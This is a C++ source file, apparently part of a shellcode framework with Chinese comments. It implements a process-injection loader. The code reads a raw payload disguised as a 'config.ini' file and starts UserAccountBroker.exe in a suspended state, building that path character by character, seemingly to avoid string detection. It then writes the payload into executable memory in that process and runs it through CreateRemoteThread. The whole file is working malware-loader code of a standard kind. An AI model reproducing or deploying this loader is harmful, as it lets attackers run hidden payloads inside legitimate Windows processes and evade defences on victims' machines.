
#include "../shellcode.h"

SC_EXPORT void main_entry() {
	LI_FN(MessageBoxA)(HWND(0), LPCSTR("explorer.exe加载shellcode"), LPCSTR(0), UINT(0));



	const char* configFile = "C:\\Users\\administrato\\Desktop\\config.ini";


	// 读取config.ini文件（32位二进制）
	HANDLE hFile = LI_FN(CreateFileA)(configFile, DWORD(GENERIC_READ), FILE_SHARE_READ, LPSECURITY_ATTRIBUTES(NULL), OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, HANDLE(NULL));
	if (hFile == INVALID_HANDLE_VALUE) {
		return;
	}

	DWORD fileSize = LI_FN(GetFileSize)(hFile, (LPDWORD)NULL);
	if (fileSize == 0) {
		LI_FN(CloseHandle)(hFile);
		return;
	}

	// 分配内存并读取shellcode
	LPVOID pShellcode = LI_FN(VirtualAlloc)((LPVOID)NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!pShellcode) {
		LI_FN(CloseHandle)(hFile);
		return;
	}

	MsgPrint("1");
	DWORD bytesRead = 0;
	if (!LI_FN(ReadFile)(hFile, pShellcode, fileSize, &bytesRead, (LPOVERLAPPED)NULL)) {
		LI_FN(VirtualFree)(pShellcode, 0, MEM_RELEASE);
		LI_FN(CloseHandle)(hFile);
		return;
	}
	LI_FN(CloseHandle)(hFile);
	MsgPrint("2");
	char targetProcess[] = { 'C',':','\\','W','i','n','d','o','w','s','\\','S','y','s','W','O','W','6','4','\\','U','s','e','r','A','c','c','o','u','n','t','B','r','o','k','e','r','.','e','x','e','\0' };

	STARTUPINFOA si = { 0 };
	si.cb = sizeof(STARTUPINFOA);
	PROCESS_INFORMATION pi = { 0 };

	// 创建进程（挂起状态）
	if (!LI_FN(CreateProcessA)(targetProcess, (LPSTR)NULL, (LPSECURITY_ATTRIBUTES)NULL, (LPSECURITY_ATTRIBUTES)NULL, FALSE, CREATE_SUSPENDED, (LPVOID)NULL, (LPCSTR)NULL, &si, &pi)) {
		// 恢复文件重定向
		return;
	}

	// 在目标进程中分配内存
	LPVOID remoteBuffer = LI_FN(VirtualAllocEx)(pi.hProcess, (LPVOID)NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!remoteBuffer) {
		MsgPrint("2.2");
		//pEnv->m_pfnCloseHandle(handle);
		//pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return;
	}

	MsgPrint("2.2.3");
	// 将shellcode写入目标进程内存
	SIZE_T bytesWritten = 0;
	if (!LI_FN(WriteProcessMemory)(pi.hProcess, remoteBuffer, pShellcode, fileSize, &bytesWritten)) {
		MsgPrint("2.3");
		//pEnv->m_pfnVirtualFreeEx(pi.hProcess, remoteBuffer, 0, MEM_RELEASE);
		//pEnv->m_pfnCloseHandle(pi.hProcess);
		//pEnv->m_pfnCloseHandle(pi.hThread);
		//pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return;
	}

	MsgPrint("3");
	// 创建远程线程执行shellcode
	HANDLE hRemoteThread = LI_FN(CreateRemoteThread)(pi.hProcess, (LPSECURITY_ATTRIBUTES)NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, (LPVOID)NULL, 0, (LPDWORD)NULL);
	if (!hRemoteThread) {
		//pEnv->m_pfnVirtualFreeEx(pi.hProcess, remoteBuffer, 0, MEM_RELEASE);
		//pEnv->m_pfnCloseHandle(pi.hProcess);
		//pEnv->m_pfnCloseHandle(pi.hThread);
		//pEnv->m_pfnVirtualFree(pShellcode, 0, MEM_RELEASE);
		return;
	}

}